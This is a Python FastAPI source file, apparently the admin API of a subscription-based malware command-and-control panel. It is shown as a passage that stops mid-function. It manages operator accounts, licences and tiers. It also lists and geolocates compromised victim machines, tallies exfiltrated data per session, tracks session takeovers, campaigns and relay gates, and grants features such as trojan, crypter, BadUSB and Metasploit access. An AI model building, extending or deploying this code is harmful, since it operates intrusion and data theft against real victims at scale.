"""Admin API — users, roles and permissions."""

import asyncio, json, time
from fastapi import HTTPException, Request
from fastapi.responses import JSONResponse

from ... import database as db
from ...audit import log_action
from ...auth import hash_password
from ...permissions import validate_permissions
from ...state import (
    ALL_ADMIN_ROLES, ROLE_LEVELS, build_token_to_user, get_request_user,
    get_request_user_id, get_role_level, is_admin, revoke_http_auth_token,
)
from ...http_utils import request_json
from ._common import _require_role, router



@router.get("/roles")
async def list_roles(request: Request):
    await _require_role(request, "support")
    from ...state import get_request_user
    caller = get_request_user(request)
    caller_role = caller.get("role", "user") if caller else "user"
    return {
        "roles": list(ROLE_LEVELS.keys()),
        "hierarchy": ROLE_LEVELS,
        "caller_role": caller_role,
        "caller_level": ROLE_LEVELS.get(caller_role, 0),
    }




@router.get("/users")
async def list_users(request: Request):
    await _require_role(request, "support")
    users = await db.list_users()
    result = []
    for u in users:
        lic = await db.get_license_for_user(u["id"])
        active = await db.is_license_active(u["id"])
        builds = await db.get_builds_for_user(u["id"])
        result.append({
            **u,
            "license_active": active,
            "license_expires": lic["expires_at"] if lic else None,
            "license_tier": lic["tier"] if lic else None,
            "license_template": lic.get("template", "") if lic else "",
            "build_count": len(builds),
            "tags": await db.get_user_tags(u["id"]),
        })
    return result




@router.get("/users/{user_id}")
async def get_user(user_id: str, request: Request):
    await _require_role(request, "support")
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_view_user", {"target_user": user_id})
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    lic = await db.get_license_for_user(user_id)
    builds = await db.get_builds_for_user(user_id)
    configs = await db.get_notification_configs(user_id)
    perms = await db.get_user_permissions(user_id)
    has_custom_perms = (await db.get_user_permissions_raw(user_id)) is not None
    import time as _t
    exp = user.get("expires_at")
    status = user.get("status", "active")
    if status == "active" and exp and exp < _t.time():
        status = "expired"

    build_list = []
    for b in builds:
        cfg = {}
        if b.get("config_json"):
            try:
                cfg = json.loads(b["config_json"]) if isinstance(b["config_json"], str) else b["config_json"]
            except Exception:
                pass
        build_list.append({
            "id": b["id"],
            "name": b["name"],
            "created_at": b["created_at"],
            "transport": cfg.get("transport", ""),
            "target_os": cfg.get("target_os", ""),
            "arch": cfg.get("arch", ""),
            "modules": [m.get("name", m) if isinstance(m, dict) else m for m in cfg.get("modules", [])],
        })

    from ...state import shell_sessions, get_exfil_dir as _ged
    import os
    sessions = []
    total_exfil = 0
    for sid, sess in shell_sessions.items():
        if getattr(sess, "user_id", None) != user_id:
            continue
        via = getattr(sess, "via", "shell")
        exfil_bytes = 0
        session_dir = _ged() / sid
        if session_dir.is_dir():
            for root, _dirs, files in os.walk(session_dir):
                for f in files:
                    try:
                        exfil_bytes += os.path.getsize(os.path.join(root, f))
                    except OSError:
                        pass
        total_exfil += exfil_bytes
        parts = sid.split("_", 2)
        hostname = parts[1] if len(parts) > 1 else ""
        sessions.append({
            "id": sid,
            "addr": sess.addr,
            "hostname": hostname,
            "os": getattr(sess, "os_type", "") or ("android" if sid.endswith("_android") else "desktop"),
            "via": via,
            "connected_at": sess.connected_at,
            "last_seen": getattr(sess, "last_seen", sess.connected_at),
            "exfil_bytes": exfil_bytes,
        })
    sessions.sort(key=lambda s: s["last_seen"], reverse=True)

    logins = await db.get_user_logins(user_id, limit=20)
    audit = await db.get_audit_log(limit=50, user_id=user_id)
    notes = await db.get_user_notes(user_id)
    user_groups = await db.get_user_groups(user_id)
    tags = await db.get_user_tags(user_id)

    return {
        "id": user["id"],
        "username": user["username"],
        "role": user["role"],
        "status": status,
        "discord_id": user.get("discord_id"),
        "telegram_chat_id": user.get("telegram_chat_id"),
        "created_at": user["created_at"],
        "last_login_at": user.get("last_login_at"),
        "last_login_ip": user.get("last_login_ip"),
        "expires_at": exp,
        "account_expired": bool(exp and exp < _t.time()),
        "license": dict(lic) if lic else None,
        "license_active": await db.is_license_active(user_id),
        "builds": build_list,
        "sessions": sessions,
        "logins": logins,
        "activity": audit,
        "exfil_total_bytes": total_exfil,
        "notes": notes,
        "notification_configs": configs,
        "permissions": perms,
        "has_custom_permissions": has_custom_perms,
        "groups": [{"id": g["id"], "name": g["name"]} for g in user_groups],
        "tags": tags,
    }




@router.get("/users/{user_id}/logins")
async def get_user_logins(user_id: str, request: Request, limit: int = 50):
    await _require_role(request, "support")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    return await db.get_user_logins(user_id, limit=min(limit, 500))




@router.post("/users/{user_id}/notes")
async def add_user_note(user_id: str, request: Request):
    await _require_role(request, "support")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    body = await request_json(request)
    text = (body.get("text") or "").strip()
    if not text:
        return JSONResponse({"error": "Note text required"}, 400)

    author_id = get_request_user_id(request)
    note = await db.add_user_note(user_id, author_id, text)
    return note




@router.delete("/users/{user_id}/notes/{note_id}")
async def delete_user_note(user_id: str, note_id: str, request: Request):
    await _require_role(request, "support")
    await db.delete_user_note(note_id)
    return {"ok": True}




@router.post("/users/{user_id}/role")
async def set_user_role(user_id: str, request: Request):
    await _require_role(request, "admin")
    body = await request_json(request)
    role = body.get("role", "")
    valid_roles = {"user"} | ALL_ADMIN_ROLES
    if role not in valid_roles:
        raise HTTPException(400, f"Role must be one of: {', '.join(sorted(valid_roles))}")
    if role in ("admin", "owner"):
        await _require_role(request, "owner")
    from ...state import get_request_user
    caller = get_request_user(request)
    target = await db.get_user_by_id(user_id)
    if target and target.get("role") == "owner" and caller.get("role") != "owner":
        raise HTTPException(403, "Cannot modify owner role")
    await db.update_user(user_id, role=role)
    await log_action(get_request_user_id(request), "admin_set_role",
                     {"target_user": user_id, "role": role})
    from ...webhooks import notify_role_changed
    asyncio.ensure_future(notify_role_changed(
        username=target["username"] if target else user_id,
        new_role=role,
        by=caller.get("username", "") if caller else "",
    ))
    return {"ok": True, "role": role}




@router.post("/users/{user_id}/expiry")
async def set_user_expiry(user_id: str, request: Request):
    await _require_role(request, "support")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    body = await request_json(request)
    expires_at = body.get("expires_at")
    if expires_at is not None and not isinstance(expires_at, (int, float)):
        raise HTTPException(400, "expires_at must be a unix timestamp or null")
    expires_at = int(expires_at) if expires_at else None
    await db.update_user(user_id, expires_at=expires_at)

    await log_action(get_request_user_id(request), "admin_set_expiry",
                     {"target_user": user_id, "expires_at": expires_at})
    return {"ok": True, "expires_at": expires_at}


VALID_STATUSES = {"active", "suspended", "disabled"}




@router.post("/users/{user_id}/status")
async def set_user_status(user_id: str, request: Request):
    await _require_role(request, "support")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    body = await request_json(request)
    status = body.get("status", "")
    if status not in VALID_STATUSES:
        raise HTTPException(400, f"Status must be one of: {', '.join(sorted(VALID_STATUSES))}")

    if status == "active" and not await db.is_license_active(user_id):
        raise HTTPException(400, "Cannot activate: user has no valid license. Grant or extend a license first.")

    await db.update_user(user_id, status=status)
    await db.revoke_all_refresh_tokens(user_id)

    side_effects = {}
    if status == "disabled":
        from ...state import shell_sessions, close_session
        killed = 0
        for sid, sess in list(shell_sessions.items()):
            if getattr(sess, "user_id", None) == user_id:
                try:
                    await close_session(sid)
                except Exception:
                    pass
                killed += 1
        side_effects["sessions_killed"] = killed

        builds = await db.get_builds_for_user(user_id)
        for b in builds:
            token = b.get("build_token")
            if token:
                revoke_http_auth_token(token)
                build_token_to_user.pop(token, None)
        side_effects["builds_revoked"] = len(builds)

    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_set_status",
                     {"target_user": user_id, "status": status, **side_effects})
    if status == "suspended":
        from ...webhooks import notify_user_suspended
        admin_user = await db.get_user_by_id(admin_id) if admin_id else None
        asyncio.ensure_future(notify_user_suspended(
            user["username"], admin_user["username"] if admin_user else ""))
    return {"ok": True, "status": status, **side_effects}




@router.post("/users/{user_id}/revoke_tokens")
async def revoke_user_tokens(user_id: str, request: Request):
    await _require_role(request, "support")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    new_ver = await db.increment_token_version(user_id)
    await db.revoke_all_refresh_tokens(user_id)

    await log_action(get_request_user_id(request), "admin_revoke_tokens",
                     {"target_user": user_id, "new_version": new_ver})
    return {"ok": True, "token_version": new_ver}




@router.delete("/users/{user_id}")
async def delete_user(user_id: str, request: Request):
    await _require_role(request, "admin")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")

    # Revoke in-memory build tokens first
    builds = await db.get_builds_for_user(user_id)
    for b in builds:
        token = b.get("build_token")
        if token:
            revoke_http_auth_token(token)
            build_token_to_user.pop(token, None)

    await db.revoke_all_refresh_tokens(user_id)

    dbc = await db.get_db()
    # Delete every table that has a FK to users(id) without ON DELETE CASCADE
    await dbc.execute("DELETE FROM builds               WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM licenses             WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM sessions             WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM user_permissions     WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM notification_configs WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM session_notes        WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM session_locks        WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM user_notes           WHERE user_id = ? OR author_id = ?", (user_id, user_id))
    await dbc.execute("DELETE FROM gates                WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM user_logins          WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM api_keys             WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM password_history     WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM announcement_dismissals WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM email_tokens            WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM totp_secrets            WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM totp_backup_codes       WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM user_notifications      WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM user_group_members      WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM campaign_members        WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM build_presets           WHERE user_id = ?", (user_id,))
    await dbc.execute("DELETE FROM user_tags               WHERE user_id = ?", (user_id,))

    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_delete_user",
                     {"target_user": user_id, "username": user["username"]})
    from ...webhooks import notify_user_deleted
    asyncio.ensure_future(notify_user_deleted(username=user["username"], by=admin_id))
    await dbc.execute("DELETE FROM users WHERE id = ?", (user_id,))
    await dbc.commit()
    return {"ok": True, "deleted": user["username"]}




@router.post("/users/create")
async def create_user(request: Request):
    await _require_role(request, "support")
    body = await request_json(request)
    username = (body.get("username") or "").strip()
    password = body.get("password") or ""
    discord_id = (body.get("discord_id") or "").strip() or None
    role = body.get("role", "user")

    if not username or len(username) < 3 or len(username) > 32:
        return JSONResponse({"error": "Username must be 3-32 characters"}, 400)
    if not password or len(password) < 6:
        return JSONResponse({"error": "Password must be at least 6 characters"}, 400)
    CREATABLE_ROLES = {"user", "support", "operator", "admin"}
    if role not in CREATABLE_ROLES:
        return JSONResponse({"error": f"Role must be one of: {', '.join(sorted(CREATABLE_ROLES))}"}, 400)
    caller = get_request_user(request)
    caller_level = get_role_level(caller.get("role", "user")) if caller else 0
    if caller_level <= get_role_level(role):
        return JSONResponse({"error": "Cannot assign a role equal to or higher than your own"}, 403)

    from ...password_policy import get_policy, validate_password, record_password
    policy = await get_policy()
    pw_errors = validate_password(password, policy)
    if pw_errors:
        return JSONResponse({"error": "; ".join(pw_errors)}, 400)

    existing = await db.get_user_by_username(username)
    if existing:
        return JSONResponse({"error": "Username already taken"}, 409)
    if discord_id:
        existing_dc = await db.get_user_by_discord_id(discord_id)
        if existing_dc:
            return JSONResponse({"error": f"Discord ID already linked to user '{existing_dc['username']}'"}, 409)

    pw_hash = hash_password(password)
    user = await db.create_user(username, pw_hash, role=role, discord_id=discord_id)
    await record_password(user["id"], pw_hash)
    import time as _t
    updates = {"password_changed_at": int(_t.time())}
    if policy.get("force_change_on_create"):
        updates["force_password_change"] = 1
    await db.update_user(user["id"], **updates)

    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_create_user",
                     {"username": username, "role": role})
    from ...webhooks import notify_new_user
    admin_user = await db.get_user_by_id(admin_id) if admin_id else None
    asyncio.ensure_future(notify_new_user(username, role, admin_user["username"] if admin_user else ""))
    await db.create_admin_notification(
        "user", f"New user: {username}",
        f"Role: {role}, created by {admin_user['username'] if admin_user else 'unknown'}",
        "#/admin")
    return {"ok": True, "user": user}




@router.post("/users/bulk")
async def bulk_user_action(request: Request):
    body = await request_json(request)
    user_ids = body.get("user_ids", [])
    action = body.get("action", "")

    if not user_ids or not isinstance(user_ids, list):
        return JSONResponse({"error": "user_ids required"}, 400)

    VALID_BULK = {"suspend", "activate", "disable", "extend", "apply_permissions",
                  "revoke_tokens", "delete", "change_tier", "force_pw_reset"}
    if action not in VALID_BULK:
        return JSONResponse({"error": f"action must be one of: {', '.join(sorted(VALID_BULK))}"}, 400)

    if action in ("delete", "change_tier"):
        await _require_role(request, "admin")
    elif action == "apply_permissions":
        await _require_role(request, "admin")
    else:
        await _require_role(request, "support")

    from ...state import shell_sessions, close_session
    admin_id = get_request_user_id(request)
    results = []

    for uid in user_ids:
        user = await db.get_user_by_id(uid)
        if not user:
            results.append({"user_id": uid, "ok": False, "error": "not found"})
            continue

        try:
            if action in ("suspend", "activate", "disable"):
                status = action if action != "activate" else "active"
                if action == "suspend":
                    status = "suspended"
                elif action == "disable":
                    status = "disabled"
                await db.update_user(uid, status=status)
                await db.revoke_all_refresh_tokens(uid)
                side = {}
                if status == "disabled":
                    killed = 0
                    for sid, sess in list(shell_sessions.items()):
                        if getattr(sess, "user_id", None) == uid:
                            try:
                                await close_session(sid)
                            except Exception:
                                pass
                            killed += 1
                    side["sessions_killed"] = killed
                    builds = await db.get_builds_for_user(uid)
                    for b in builds:
                        token = b.get("build_token")
                        if token:
                            revoke_http_auth_token(token)
                            build_token_to_user.pop(token, None)
                    side["builds_revoked"] = len(builds)
                results.append({"user_id": uid, "ok": True, "status": status, **side})

            elif action == "extend":
                days = int(body.get("days", 30))
                lic = await db.get_license_for_user(uid)
                if not lic:
                    results.append({"user_id": uid, "ok": False, "error": "no license"})
                    continue
                current_exp = lic["expires_at"] or 0
                base = max(current_exp, int(time.time()))
                new_exp = base + days * 86400
                dbc = await db.get_db()
                await dbc.execute("UPDATE licenses SET expires_at = ?, revoked = 0 WHERE id = ?",
                                  (new_exp, lic["id"]))
                await dbc.commit()
                results.append({"user_id": uid, "ok": True, "expires_at": new_exp})

            elif action == "apply_permissions":
                permissions = body.get("permissions", {})
                await db.set_user_permissions(uid, permissions, updated_by=admin_id)
                results.append({"user_id": uid, "ok": True})

            elif action == "revoke_tokens":
                new_ver = await db.increment_token_version(uid)
                await db.revoke_all_refresh_tokens(uid)
                results.append({"user_id": uid, "ok": True, "token_version": new_ver})

            elif action == "change_tier":
                new_tier = body.get("tier", "")
                if new_tier not in db.TIER_LIMITS:
                    results.append({"user_id": uid, "ok": False, "error": f"unknown tier '{new_tier}'"})
                    continue
                lic = await db.get_license_for_user(uid)
                if not lic:
                    results.append({"user_id": uid, "ok": False, "error": "no license"})
                    continue
                await db.update_license_tier_template(lic["id"], new_tier, lic.get("template", ""))
                results.append({"user_id": uid, "ok": True, "tier": new_tier})

            elif action == "force_pw_reset":
                await db.update_user(uid, force_password_change=1)
                results.append({"user_id": uid, "ok": True})

            elif action == "delete":
                builds = await db.get_builds_for_user(uid)
                for b in builds:
                    token = b.get("build_token")
                    if token:
                        revoke_http_auth_token(token)
                        build_token_to_user.pop(token, None)
                    await db.delete_build(b["id"])
                lic = await db.get_license_for_user(uid)
                if lic:
                    await db.revoke_license(lic["id"])
                await db.revoke_all_refresh_tokens(uid)
                dbc = await db.get_db()
                await dbc.execute("DELETE FROM user_permissions     WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM notification_configs WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM sessions             WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM session_notes        WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM session_locks        WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM user_notes           WHERE user_id = ? OR author_id = ?", (uid, uid))
                await dbc.execute("DELETE FROM gates                WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM user_logins          WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM api_keys             WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM password_history     WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM announcement_dismissals WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM email_tokens            WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM totp_secrets            WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM totp_backup_codes       WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM user_notifications      WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM user_group_members      WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM campaign_members        WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM build_presets           WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM user_tags               WHERE user_id = ?", (uid,))
                await dbc.execute("DELETE FROM users WHERE id = ?", (uid,))
                await dbc.commit()
                results.append({"user_id": uid, "ok": True, "deleted": user["username"]})

        except Exception as exc:
            results.append({"user_id": uid, "ok": False, "error": str(exc)})

    await log_action(admin_id, "admin_bulk_users",
                     {"action": action, "count": len(user_ids),
                      "succeeded": sum(1 for r in results if r.get("ok"))})
    return {"ok": True, "action": action, "results": results}




@router.get("/permissions/defaults")
async def get_permission_defaults(request: Request):
    await _require_role(request, "support")
    return {
        "default": db.DEFAULT_PERMISSIONS,
        "tiers": db.TIER_LIMITS,
        "templates": db.PERM_TEMPLATES,
        "tier_names": [k for k in db.TIER_LIMITS.keys() if k not in ("standard", "enterprise")],
        "template_names": list(db.PERM_TEMPLATES.keys()),
    }




@router.get("/permissions")
async def list_all_permissions(request: Request):
    await _require_role(request, "support")
    return await db.list_user_permissions()




@router.get("/users/{user_id}/permissions")
async def get_user_permissions(user_id: str, request: Request):
    await _require_role(request, "support")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    raw = await db.get_user_permissions_raw(user_id)
    effective = await db.get_user_permissions(user_id)
    lic = await db.get_license_for_user(user_id)
    return {
        "user_id": user_id,
        "username": user["username"],
        "has_custom": raw is not None,
        "custom": raw["permissions"] if raw else None,
        "effective": effective,
        "tier": lic["tier"] if lic else None,
        "tier_template": lic.get("template", "") if lic else "",
        "tier_defaults": db.get_default_permissions(
            lic["tier"] if lic else "basic",
            lic.get("template", "") if lic else ""
        ),
    }




@router.put("/users/{user_id}/permissions")
async def set_user_permissions(user_id: str, request: Request):
    await _require_role(request, "admin")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    body = await request_json(request)
    permissions = body.get("permissions", {})
    # Strip unknown keys and coerce bool-like ints before validation
    valid_keys = set(db.DEFAULT_PERMISSIONS.keys())
    permissions = {k: v for k, v in permissions.items() if k in valid_keys}
    for key in ("can_use_trojan", "can_use_crypter", "can_use_disguise",
                "can_use_remote_desktop", "can_use_delivery", "can_use_badusb",
                "can_use_playbooks", "can_use_scheduler", "can_send_commands",
                "can_upgrade_sessions", "can_use_bulk_commands", "can_create_gates",
                "msf_enabled"):
        if key in permissions and not isinstance(permissions[key], bool):
            permissions[key] = bool(permissions[key])
    errors = validate_permissions(permissions)
    if errors:
        return JSONResponse({"error": "Invalid permissions", "details": errors}, 400)

    admin_id = get_request_user_id(request)
    await db.set_user_permissions(user_id, permissions, updated_by=admin_id)
    effective = await db.get_user_permissions(user_id)
    await log_action(admin_id, "admin_set_permissions", {"target_user": user_id})

    if "msf_enabled" in permissions:
        from ...msf_manager import ensure_user_instance, kill_user_instance
        if permissions["msf_enabled"]:
            asyncio.ensure_future(ensure_user_instance(user_id))
        else:
            asyncio.ensure_future(kill_user_instance(user_id))

    return {"ok": True, "effective": effective}




@router.patch("/users/{user_id}/permissions")
async def patch_user_permissions(user_id: str, request: Request):
    await _require_role(request, "admin")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    body = await request_json(request)
    updates = body.get("updates", {})
    errors = validate_permissions(updates)
    if errors:
        return JSONResponse({"error": "Invalid permissions", "details": errors}, 400)

    admin_id = get_request_user_id(request)
    effective = await db.update_user_permissions(user_id, updates, updated_by=admin_id)
    await log_action(admin_id, "admin_patch_permissions", {"target_user": user_id})

    if "msf_enabled" in updates:
        from ...msf_manager import ensure_user_instance, kill_user_instance
        if updates["msf_enabled"]:
            asyncio.ensure_future(ensure_user_instance(user_id))
        else:
            asyncio.ensure_future(kill_user_instance(user_id))

    return {"ok": True, "effective": effective}




@router.patch("/users/{user_id}/tier")
async def patch_user_tier(user_id: str, request: Request):
    if not is_admin(request):
        raise HTTPException(403, "Admin only")
    body = await request_json(request)
    tier = body.get("tier")
    template = body.get("template", "")
    if not tier:
        raise HTTPException(400, "tier required")
    if tier not in db.TIER_LIMITS:
        raise HTTPException(400, f"Unknown tier '{tier}'")
    if template and template not in db.PERM_TEMPLATES:
        raise HTTPException(400, f"Unknown template '{template}'")
    lic = await db.get_license_for_user(user_id)
    if not lic:
        raise HTTPException(404, "User has no license")
    await db.update_license_tier_template(lic["id"], tier, template)
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_change_tier",
                     {"target_user": user_id, "tier": tier, "template": template})
    effective = await db.get_user_permissions(user_id)
    return {"ok": True, "tier": tier, "template": template, "effective": effective}




@router.delete("/users/{user_id}/permissions")
async def reset_user_permissions(user_id: str, request: Request):
    await _require_role(request, "admin")
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")
    await db.delete_user_permissions(user_id)
    effective = await db.get_user_permissions(user_id)

    await log_action(get_request_user_id(request), "admin_reset_permissions",
                     {"target_user": user_id})
    return {"ok": True, "reset_to_tier_defaults": True, "effective": effective}




@router.get("/stats")
async def admin_stats(request: Request):
    await _require_role(request, "support")
    users = await db.list_users()
    active = 0
    for u in users:
        if await db.is_license_active(u["id"]):
            active += 1
    all_builds = await db.get_all_builds()
    return {
        "total_users": len(users),
        "active_users": active,
        "total_builds": len(all_builds),
    }




@router.get("/sessions")
async def admin_sessions(request: Request):
    await _require_role(request, "support")
    from ...state import (
        shell_sessions, http_sessions_rev, http_pending_cmds, get_exfil_dir as _ged,
    )
    from ...geolookup import _cache as _geo_cache
    import os as _os
    import time as _time

    filt_user_id    = request.query_params.get("user_id") or None
    filt_os         = (request.query_params.get("os") or "").lower() or None
    filt_transport  = (request.query_params.get("transport") or "").lower() or None
    filt_country    = (request.query_params.get("country") or "").upper() or None
    filt_q          = (request.query_params.get("q") or "").lower() or None
    filt_taken_over = request.query_params.get("taken_over") == "1"
    filt_online     = request.query_params.get("online") == "1"
    filt_campaign   = request.query_params.get("campaign_id") or None

    user_cache = {}
    async def _username(uid):
        if not uid:
            return None
        if uid not in user_cache:
            u = await db.get_user_by_id(uid)
            user_cache[uid] = u["username"] if u else None
        return user_cache[uid]

    now = _time.time()
    results = []
    for sid, sess in shell_sessions.items():
        uid = getattr(sess, "user_id", None)
        via = getattr(sess, "via", "shell")
        os_type = getattr(sess, "os_type", "")
        addr = sess.addr or ""
        last_seen = getattr(sess, "last_seen", sess.connected_at)

        if filt_user_id and uid != filt_user_id:
            continue
        if filt_transport and via.lower() != filt_transport:
            continue
        if filt_taken_over and not getattr(sess, "taken_over_by", None):
            continue
        if filt_online and (now - last_seen) > 60:
            continue

        pending = 0
        if via == "http":
            raw_sid = http_sessions_rev.get(sid)
            if raw_sid:
                cmds = http_pending_cmds.get(raw_sid, "")
                pending = len(cmds.strip().split("\n")) if cmds.strip() else 0

        exfil_bytes = 0
        session_dir = _ged() / sid
        if session_dir.is_dir():
            for root, _dirs, files in _os.walk(session_dir):
                for f in files:
                    try:
                        exfil_bytes += _os.path.getsize(_os.path.join(root, f))
                    except OSError:
                        pass

        parts = sid.split("_", 2)
        hostname = parts[1] if len(parts) > 1 else ""
        os_val = os_type or ("android" if sid.endswith("_android") else "desktop")

        if filt_os and os_val.lower() != filt_os:
            continue

        if filt_q and not (
            filt_q in sid.lower() or
            filt_q in hostname.lower() or
            filt_q in addr.lower()
        ):
            continue

        if filt_country:
            geo = _geo_cache.get(addr) or {}
            if geo.get("country_code", "").upper() != filt_country:
                continue

        taken_over_by = getattr(sess, "taken_over_by", None)
        original_uid = getattr(sess, "original_user_id", None)
        camp_id = getattr(sess, "campaign_id", None)

        if filt_campaign and camp_id and camp_id != filt_campaign:
            continue

        results.append({
            "id": sid,
            "addr": addr,
            "hostname": hostname,
            "os": os_val,
            "via": via,
            "user_id": uid,
            "username": await _username(uid),
            "connected_at": sess.connected_at,
            "last_seen": last_seen,
            "exfil_bytes": exfil_bytes,
            "pending_commands": pending,
            "taken_over_by": taken_over_by,
            "original_user_id": original_uid,
            "original_username": await _username(original_uid) if original_uid else None,
            "campaign_id": camp_id,
        })

    results.sort(key=lambda s: s["last_seen"], reverse=True)
    return results




@router.get("/sessions/geo")
async def admin_sessions_geo(request: Request):
    await _require_role(request, "support")
    from ...state import shell_sessions
    from ...geolookup import lookup as geo_lookup

    user_cache = {}
    async def _username(uid):
        if not uid:
            return None
        if uid not in user_cache:
            u = await db.get_user_by_id(uid)
            user_cache[uid] = u["username"] if u else None
        return user_cache[uid]

    seen_ips: dict[str, dict] = {}
    results = []
    for sid, sess in shell_sessions.items():
        ip = sess.addr
        if ip not in seen_ips:
            geo = await geo_lookup(ip)
            seen_ips[ip] = geo
        geo = seen_ips[ip]
        if not geo or not geo.get("lat"):
            continue

        parts = sid.split("_", 2)
        hostname = parts[1] if len(parts) > 1 else ""
        os_type = getattr(sess, "os_type", "")

        results.append({
            "id": sid,
            "addr": ip,
            "hostname": hostname,
            "os": os_type or ("android" if sid.endswith("_android") else "desktop"),
            "user_id": getattr(sess, "user_id", None),
            "username": await _username(getattr(sess, "user_id", None)),
            "lat": geo["lat"],
            "lng": geo["lng"],
            "country": geo.get("country", ""),
            "city": geo.get("city", ""),
            "isp": geo.get("isp", ""),
            "connected_at": sess.connected_at,
            "last_seen": getattr(sess, "last_seen", sess.connected_at),
        })

    return results




@router.delete("/sessions/geo/cache")
async def admin_clear_geo_cache(request: Request):
    await _require_role(request, "operator")
    from ...geolookup import _cache
    _cache.clear()
    return {"ok": True}




@router.get("/logins/geo")
async def admin_logins_geo(request: Request, since: int = None, until: int = None,
                            user_id: str = None, country: str = None):
    await _require_role(request, "support")
    return await db.get_recent_logins_geo(limit=500, since=since, until=until,
                                           user_id=user_id, country=country)




@router.get("/gates")
async def admin_gates(request: Request):
    await _require_role(request, "support")
    from ...gate_monitor import get_gate_health
    from ...state import shell_sessions

    gates = await db.get_all_gates()
    health = get_gate_health()

    user_cache = {}
    async def _username(uid):
        if not uid:
            return None
        if uid not in user_cache:
            u = await db.get_user_by_id(uid)
            user_cache[uid] = u["username"] if u else None
        return user_cache[uid]

    now = int(time.time())
    results = []
    for g in gates:
        gid = g["id"]
        uid = g["user_id"]
        token = g.get("token", "")
        last_seen = g.get("last_seen", 0)

        transports = g.get("transports_json", "[]")
        try:
            transports = json.loads(transports) if isinstance(transports, str) else transports
        except Exception:
            transports = []

        session_count = sum(
            1 for s in shell_sessions.values()
            if getattr(s, "user_id", None) == uid
        )

        gate_health = health.get(gid, {})

        results.append({
            "id": gid,
            "name": g.get("name", ""),
            "user_id": uid,
            "username": await _username(uid),
            "token_masked": token[:8] + "…" if len(token) > 8 else token,
            "transports": transports,
            "listen_port": g.get("listen_port", 443),
            "last_seen": last_seen,
            "status": "alive" if last_seen and (now - last_seen) < 120 else "dead",
            "created_at": g.get("created_at", 0),
            "sessions": session_count,
            "health": gate_health if gate_health else None,
        })

    results.sort(key=lambda g: g["last_seen"], reverse=True)
    return results




@router.get("/gates/{gate_id}")
async def admin_gate_detail(gate_id: str, request: Request):
    await _require_role(request, "support")
    from ...gate_monitor import get_gate_health
    from ...state import shell_sessions

    gates = await db.get_all_gates()
    g = next((x for x in gates if x["id"] == gate_id), None)
    if not g:
        raise HTTPException(404, "Gate not found")

    transports = g.get("transports_json", "[]")
    try:
        transports = json.loads(transports) if isinstance(transports, str) else transports
    except Exception:
        transports = []

    u = await db.get_user_by_id(g["user_id"])
    username = u["username"] if u else None

    now = int(time.time())
    config = {
        "id": gate_id,
        "name": g.get("name", ""),
        "owner": username,
        "transports": transports,
        "listen_port": g.get("listen_port", 443),
        "created_at": g.get("created_at", 0),
        "last_seen": g.get("last_seen", 0),
        "status": "alive" if g.get("last_seen") and (now - g["last_seen"]) < 120 else "dead",
        "health": get_gate_health().get(gate_id),
    }

    # Attached sessions: live in-memory sessions with matching gate_id
    attached = []
    for folder, s in shell_sessions.items():
        if getattr(s, "gate_id", None) == gate_id:
            attached.append({
                "id": folder,
                "hostname": getattr(s, "hostname", None) or folder[:16],
                "addr": getattr(s, "addr", ""),
                "os": getattr(s, "os_type", ""),
                "user_id": getattr(s, "user_id", ""),
                "last_seen": getattr(s, "last_seen", 0),
                "via": getattr(s, "via", ""),
            })

    # Also check DB for sessions with this gate_id that may no longer be live
